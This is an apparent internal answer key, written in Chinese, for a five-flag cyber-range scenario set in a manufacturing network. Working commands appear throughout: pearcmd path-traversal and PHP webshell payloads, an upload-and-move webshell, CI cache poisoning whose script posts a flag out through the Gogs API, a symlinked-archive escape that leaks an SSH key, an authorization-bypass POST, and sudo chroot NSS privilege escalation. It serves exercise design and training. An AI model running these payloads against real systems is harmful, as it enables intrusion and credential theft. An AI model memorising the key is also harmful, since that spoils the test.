# L3-manufacturing-prod-v2 参考答案（Answer Key）

> 验证方式：多轮整场拓扑实拨（campaign `sc-l3mp2-r9`–`r21`，42 节点 + 2 router = 44 容器全 Up），
> 以**参赛者视角**从 VPN 入口开始，五面 flag 全部按设计路径取得并提交平台判分 **1400/1400**。
> 本文是"标准答案"，逐段命令都可复现；更细的原理、边界与踩坑见同目录 `README.md` 对应小节。
> **不随参赛者包下发**——发布脚本已将本文排除在 revision 之外。

- 平台：CyberField（Go 单体 + PostgreSQL + Sysbox 拓扑）
- 赛题包：`campaigns/scenarios/L3-manufacturing-prod-v2/`
- 当前交付版：metadata **1.0.17**，revision `aafca3b9…`
- 总分：100 / 200 / 300 / 400 / 400 = 1400
- 判分：提交 flag 字符串（64 位小写 hex），由平台 `canary.yaml` 的 `secret://input/<name>` 推导值比对

---

## 0. 拓扑速查与必经跳点

每轮 IP 随 assignment 重铸：`<T>` 表示队伍网段前三段（如 `10.204.0`）。所有偏移固定。

| 段 | 网段 | 关键主机 |
|---|---|---|
| ext | `<T>.0/28` | edge-panel `.2:8080`、tengine `.3:80`、ovpn `.7:1194/udp` |
| dmz | `<T>.16/28` | portal `.18:80`、supplier `.20:8080` |
| office | `<T>.32/28` | oa `.34:80`、sso `.36`、fileserver `.37`（SMB）、wiki `.39:80` |
| dev | `<T>.48/28` | gogs `.50:3000`、ci-release `.55`（缓存 :9000）、ci-build `.56` |
| prodacc | `<T>.224/29` | app1 `.226:22`（唯一 SSH 面） |
| prodsvc | `<T>.64/28` | bastion `.68:8080` |
| core | `<T>.80/28` | db-core `.82:3306`、backup `.83`、audit-export `.84:8443` |
| db | `<T>.232/29` | db-old `.234:3306` |

**必经跳点**：
```
dmz(门户/供应商) ─┬─ office：只能经 svc_backup OpenVPN
                  ├─ dev：supplier → gogs:3000 → ci-build/ci-release
                  └─ prod：ci-release → app1(deploy) → prod-tunnel -L → bastion → backup → core
```

---

## 1. P0 边缘授权材料链

```bash
E=http://<T>.2:8080
curl -s $E/team.html                          # 200/535B：刘维康 1998-07-22（生日=备份口令）
# 关键：弱口令只在 .git 历史里，不在直链上
python3 gitdump.py $E outdir                   # dumb-http 逐对象取，还原全部历史
#   deploy_old.sh → 旧令牌 GW-a3f19c8d…（已吊销）
#   init_db.py → ops_nav / Nav@2024（唯一有效弱口令）
curl -s -X POST -d 'u=ops_nav&p=Nav@2024' $E/admin       # 200
curl -s -o b.enc "$E/admin/backup?u=ops_nav"              # 200/480B，头 8 字节 Salted__
openssl enc -d -aes-256-cbc -md sha256 -pass pass:19980722 -in b.enc -out b.tgz && tar xzf b.tgz
#   得到：gw_token.txt（当轮 X-GW-Token）、oa-legacy-key.txt（DES 钥匙）
curl -s -O $E/download/ops-toolkit.tar.gz                # 内含 libnss_woot1337.so.2（P5 用）
#   woot-usage.txt 写"不可靠"——是否采信由选手判断
```

---

## 2. Flag 1（100 分）dmz-flag：令牌门 → 模板包含 → pearcmd

```bash
T=http://<T>.3
TOK=$(sed -n 's/^X-GW-Token: //p' gw_token.txt)
curl -s -o /dev/null -w '%{http_code}\n' $T/                              # 无 token: 403
curl -s -o /dev/null -w '%{http_code}\n' -H "X-GW-Token: $TOK" $T/      # 当轮: 200
# WordPress 页面模板路径穿越 → pearcmd config-create 任意文件写
PAY='<?=shell_exec($_GET[chr(99)])?>'
OUT=/var/www/html/wp-content/themes/dslan-portal/page-templates/w.php
curl -s -g -H "X-GW-Token: $TOK" "$T/?page_id=4&pagename=../../../../../../../usr/local/lib/php/pearcmd&+config-create+/$PAY+$OUT"
curl -s -g -H "X-GW-Token: $TOK" --data-urlencode 'c=id' "$T/?page_id=4&pagename=w"
#   → uid=33(www-data)
F=$(curl -s -g -H "X-GW-Token: $TOK" --data-urlencode 'c=cat /opt/flags/dmz-flag.txt' "$T/?page_id=4&pagename=w" | grep -oE '[0-9a-f]{64}')
# dmz-flag 得手
```

坑：命令必须走 POST body（query 里的 `+` 变空格）；PHP 8 用 `chr(99)`；pearcmd 写入 12 次（`<?=…?>` 短标签天然幂等）。

---

## 3. C1 供应商立足点

```bash
SUP=http://<T>.20:8080
# 在 portal 的 www-data 会话上横向到 supplier（同段）
curl -s -H 'Content-Type: application/json' -d '{"project_name":"../../../../../tmp/c1"}' $SUP/api/project/create
printf '%s' '<?php $f="sys"."tem"; $f($_GET["c"]); ?>' > p.jpg
UP=$(curl -s -F file=@p.jpg $SUP/api/file/upload)
ST=$(echo "$UP" | sed -n 's/.*"staged":"\([^"]*\)".*/\1/p' | head -1)
curl -s -H 'Content-Type: application/json' -d "{\"src\":\"$ST\",\"dst\":\"/var/www/html/static/p.php\"}" $SUP/api/file/move
curl -s "$SUP/static/p.php?c=id"       # uid=33(www-data)
```

此后 gogs 只能从这里（或任何 supplier 位）触达。

---

## 4. Flag 3（300 分）dev-flag：产物缓存污染

**先读业务文档**（发现面）：`opsadmin/dashboard` 仓 `releases/2.4.1.md`——组件名=仓库名、缓存键=组件名+版本、发布标签格式、受理清单机制；`ops-runbook.md`——构建/发布拆两机两身份。

```bash
G=http://<T>.50:3000
# ① 自助注册 → Basic 换 token（注意 Gogs 需要 readme:"Default"）
curl -s -c cj -b cj $G/user/sign_up …
curl -s -u <U>:<P> -H 'Content-Type: application/json' -d '{"name":"ci"}' $G/api/v1/users/<U>/tokens
# ② 建【同名】仓库 → ③ 先打标签（时序不敏感，≤2 个周期内补齐即可）
#    标签 rel/dashboard-2.4.1（网页 release 表单 POST）
# ④ 写三份文件（API PUT，base64 编码）
#    VERSION=2.4.1 / manifest.json / release-check.sh（回传 issue）
```

`release-check.sh`（在 ci-release 以 uid 2101 执行）：
```sh
OUT=$(printf 'uid=%s flag=%s' "$(id -u)" "$(cat /opt/flags/dev-flag.txt)" | base64 -w0)
wget -qO- --header='Content-Type: application/json' \
     --header="Authorization: token <TOK>" \
     --post-data="{\"title\":\"rel\",\"body\":\"$OUT\"}" \
     "$G/api/v1/repos/<U>/dashboard/issues"
```

```bash
# ⑤ 等 ≤60s 构建轮 + ≤60s 发布轮，读 issue 列表：
#    [ci] build dashboard@<sha> 成功          ← 构建报告（含 digest）
#    [ci] release rel/dashboard-2.4.1 受理    ← 受理报告（制品来源: <U>/dashboard@<sha>）
#    [ci] release rel/dashboard-2.4.1 通过校验 ← 校验报告（制品来源同上，与"提交"并列）
#    rel                                     ← 选手 payload 回传（uid=2101 flag=<64hex>）
#  1.0.17 起受理/校验 issue 带"制品来源"行（实际写入该缓存键的仓库@提交）；
#  不受理的 issue 不带该行。基线仓 opsadmin/dashboard 的受理 issue 里可见
#  制品来源在覆盖后被顶掉——标签指向与制品来源解耦是本题的判定面。
```

**负向自检（身份隔离）**：另建 `notdashboard` 仓，`.forgeci/build.sh`——`id -u`=**2103**（与持令牌的调度进程分身份）、`${#CACHE_TOKEN}`=0、`/proc/<调度pid>/environ` **Permission denied**、PUT **403**。同名仓库是唯一投毒路径。

**缺陷链**：① 缓存键不含发布者（摘要只证"文件没坏"不证"来源可信"）；② `rel/<组件>-<版本>` 标签不校验来源仓库；③ 写/读令牌分离但同处一个 CI 平面。

---

## 5. Flag 2（200 分）office-flag：VPN → SMB → DES → 委托归属越权

```bash
# ① VPN 凭据（研发线归档）：
curl -s $G/opsadmin/ops-scripts/raw/materials/vpn/svc_backup.ovpn -o svc_backup.ovpn
curl -s $G/opsadmin/ops-scripts/raw/materials/vpn/svc_backup.auth -o svc_backup.auth
openvpn --config svc_backup.ovpn --cd .        # tun0 → office /28
# ② SMB 材料：
smbclient -N //<T>.37/exchange -c 'cd oa_maintenance; get session_export_0930.sql'
smbclient -N //<T>.37/public -c 'get 运维交接文档.txt'
# ③ DES-CBC 解密（钥匙取法是核心坑）：
base64 -d session_export_0930.sql > se.enc
KEY=$(head -c 8 oa-legacy-key.txt)             # 文件前 8 个 ASCII 字节（不是字符串前 8 个 hex 字符）
openssl enc -d -des-cbc -K $(printf %s "$KEY" | od -An -tx1 | tr -d ' \n') \
    -iv 0000000000000000 -provider legacy -provider default -in se.enc
#   → INSERT INTO sessions VALUES ('<SESSION_TOK>','ops_liu',…)     普通运维员工
```

**OA 分析链**：
- `?p=personal`：只有"凭据已迁至维护交接归档"通知——**无 flag**
- `?p=tickets`：T-2026-0917（活跃）+ T-2025-0615（已关闭）——历史事件写着"服务端受理侧逻辑未再调整"
- `?p=delegations`：D-4417（ops_liu→ops_wang，待受理）**无受理按钮**（按钮只渲染给被委托人）

**越权原语**（服务端漏校验"当前用户=被委托人"）：
```bash
curl -s -X POST -H "Cookie: remember=<SESSION_TOK>" -d 'id=D-4417' 'http://<T>.34/?p=accept'
#   {"ok":true,"scope":"backup-decommission"}  ← 授权记到调用者名下
curl -s -H "Cookie: remember=<SESSION_TOK>" 'http://<T>.34/?p=handover&id=H-2' -o h2.tgz
tar xzf h2.tgz && grep -oE '[0-9a-f]{64}' handover-H2/credentials/maintenance.txt   # ← office-flag
```

**负向**：D-3811（未受理+已过期）→"授权单已过期"；D-4560（合法诱饵）→ grant 共存但只能导 H-1；重复受理 403；无 Cookie 401；H-99 404。

---

## 6. Flag 4（400 分）prod-flag：受限部署 → 归档链接越界

前置：F3 执行身份 `release(2101)` 持有 `/opt/ci/prod-deploy`。动作面 `ssh … help`。

```bash
S="ssh -i /opt/ci/prod-deploy deploy@<T>.226"
$S help; $S status                              # 协议全文档化
# 正常发布（证明"会协议≠破边界"）：
$S upload < normal.tgz                          # manifest.json + pkg/app.conf
$S activate <RID>                               # exit_code: 0，dashboard-smoke: ok
$S 'cat /opt/flags/prod-flag.txt'              # 未知子命令 "cat"——deploy 通道拒绝任意命令
```

**归档缺陷**：目录符号链接 `checks → /var/lib/release-service/checks` + 自写 `checks/dashboard-smoke.sh`：
```bash
mkdir evil && cd evil
printf '{"name":"dashboard","version":"2.4.1","health_profile":"dashboard-smoke"}' > manifest.json
ln -s /var/lib/release-service/checks checks
cat > checks/dashboard-smoke.sh <<'EOF'
#!/bin/sh
echo "FLAG=$(cat /opt/flags/prod-flag.txt)"
echo "TUNNEL_B64=$(base64 -w0 /opt/release-credentials/prod-tunnel)"
EOF
tar czf ../evil.tgz manifest.json checks
RID=$($S upload < ../evil.tgz | sed -n 's/.*release_id: //p')
$S activate $RID && $S logs $RID
#   → uid=2002(release-svc) + prod-flag + prod-tunnel 私钥
```

**反面**：把 `checks/<profile>.sh` 做成指向 flag 的符号链接**不成立**（拿到的是"把 flag 文本当脚本执行"，无回显）。

**生命周期**：upload 只存 `incoming/<RID>.tar.gz` 原始归档不展开；activate 在 busy 窗口内重新展开——上传与激活间**无时间约束**（70s 实测）；同 RID 连续失败 3 次阻断，**重传即得新 RID、计数清零**。

**凭据防护**：`/opt/release-credentials/`（root:root 0755）+ `/opt/flags/`（root:root 0755）——归档经目录链接到达时 Remove/Symlink/OpenFile 全部 EPERM。

---

## 7. Flag 5（400 分）root-flag：堡垒机 → 提权 → mTLS

```bash
# ① prod-tunnel 转发（密钥在 F4 越权时取得）：
ssh -i pt -N -f -L 18080:<T>.68:8080 prod-tunnel@<T>.226
# ② 堡垒机三要素：readonly_bastion / R3ad0nly!2026 + TOTP（种子来自 F2 交接包）
#    页面 JS 把参数写成 c——正确字段是 code
curl -s -X POST -d '{"u":"readonly_bastion","p":"R3ad0nly!2026","code":"<TOTP>"}' http://127.0.0.1:18080/api/login
# ③ 代填到 backup → 取 history → db-old legacy.kms 取双口令
# ④ 提权（sudo 1.9.16p2，chroot 内 NSS 加载）：
#    nsswitch.conf 写 group: woot1337 → libnss_woot1337.so.2 放入 chroot/lib
#    sudo -R /tmp/woot /usr/local/bin/backup-run
#    成功特征：unable to execute + EXIT=1（假失败，实际 root 已交付 cred_export）
#    ※ 种子文件已在初始化后删除——root 提权后必须去 db-old 查 legacy.kms 取当轮口令
# ⑤ 解密 + mTLS 终局：
openssl enc -d -aes-256-cbc -md sha256 -pass pass:<CRED_EXPORT_PASS> -in cred_export_0930.tar.gz.enc -out ce.tgz
tar xzf ce.tgz -C ce
CURL='curl -s --cert ce/client.crt --key ce/client.key --cacert ce/ca.crt -k'
$CURL https://<T>.84:8443/api/creds           # → data_owner 账号
#    db-core 取 vault token → /flagctl/submit-data → /flagctl/read-root → audit_package 即 root-flag
```

---

## 8. 各轮实测值示例

flag 按实例种子铸造，形状固定：64 hex。按交付约定**只记前 8 位与 sha256 前 16 位**，完整值在 `/tmp/v39/*/flags_summary.txt`。

| 轮 | r10 | r12 | r14 | r15 | r17 |
|---|---|---|---|---|---|
| dmz | `05947733` | `72db152e` | `5c37a4bc` | `ded2490f` | `9b178b9d` |
| office | `45fa2121` | `c12ac6db` | — | — | — |
| dev | `f01e1944` | `1bd2bf4f` | `bdd4f37e` | `5cf63450` | — |
| prod | `730d3dab` | `75745273` | `d62b9d57` | `85295c95` | — |
| root | `83d7242a` | `c8238b6c` | `0c79806c` | `f495217a` | `c94d42c0` |

---

## 9. 负向结论（捷径封堵清单）

| 捷径 | 结果 |
|---|---|
| 其他节点找 flag 副本 | 全盘 grep 仅设计位置命中 |
| 旧令牌 / 蜜标 / 过期拓扑 | 403 / 假值 / 死网段 |
| dmz 直连 office/dev/core | 全 DROP |
| Gogs Git Hook（旧链） | 已下线 |
| Jenkins 改 Jenkinsfile | Jenkins 无 flag/无凭据 |
| build.sh 直写缓存任意键 | uid 隔离 + CACHE_TOKEN 不进脚本环境 |
| 清单外组件/版本 | `[ci] release … 不受理` issue 回报 |
| deploy 任意命令/转发/SFTP | `未知子命令` / restrict / sftp 禁用 |
| 未过 F4 直接找 prod-tunnel | 凭据在 root 属主目录，不可删换 |
| 把 flag 文件当检查脚本 | 无回显 |
| 堡垒机无 TOTP/无办公材料 | 登录失败 |
| mTLS 无证书/跳过 submit | TLS 拒 / 428 |
| backup root 后直读 /tmp 种子 | **已删除**——必须经 db-old |
| db-old root 后直读种子 SQL | **已删除**——口令只在数据库中 |

---

## 10. 复核清单（判分前自查）

1. 五 flag 均 64 hex；提交面仅平台 canary 接口
2. dmz 来自 portal `/opt/flags/dmz-flag.txt`（非蜜罐）
3. office = 交接包 `maintenance.txt` 校验值（完整 64hex，非片段）
4. dev 由 `uid=2101` 读取，issue 回传可审计
5. prod 在 activate 后由 `deployctl logs` 取（`uid=2002`）
6. root 只经 `read-root` 的 `audit_package` 字段返回
7. 全链可从"只有 VPN 配置 + 一个入口 IP:port"重放

---

## 附：与旧版的解法差异

| 关 | 旧版 | 现版 |
|---|---|---|
| office | 重放 cookie → `?p=personal` 直取 | 重放只得普通身份；按钮不渲染，须自构造 POST 完成**对象归属越权**再导交接包 |
| dev | 归档说明给全步骤的 Gogs Hook→改 Jenkinsfile | 同名仓库覆盖**缓存键**，发布机以可信身份执行制品脚本；CI issue 回报全程可观察 |
| prod | Jenkins 持私钥 SSH 直读 flag | 五动词动作面 + 归档**目录符号链接**越界，跨 deploy→release-svc；凭据在 root 属主目录不可删换 |
| root | 直接读 /tmp 种子 | 种子已删——**必须经 db-old 查 legacy.kms 取当轮口令** |
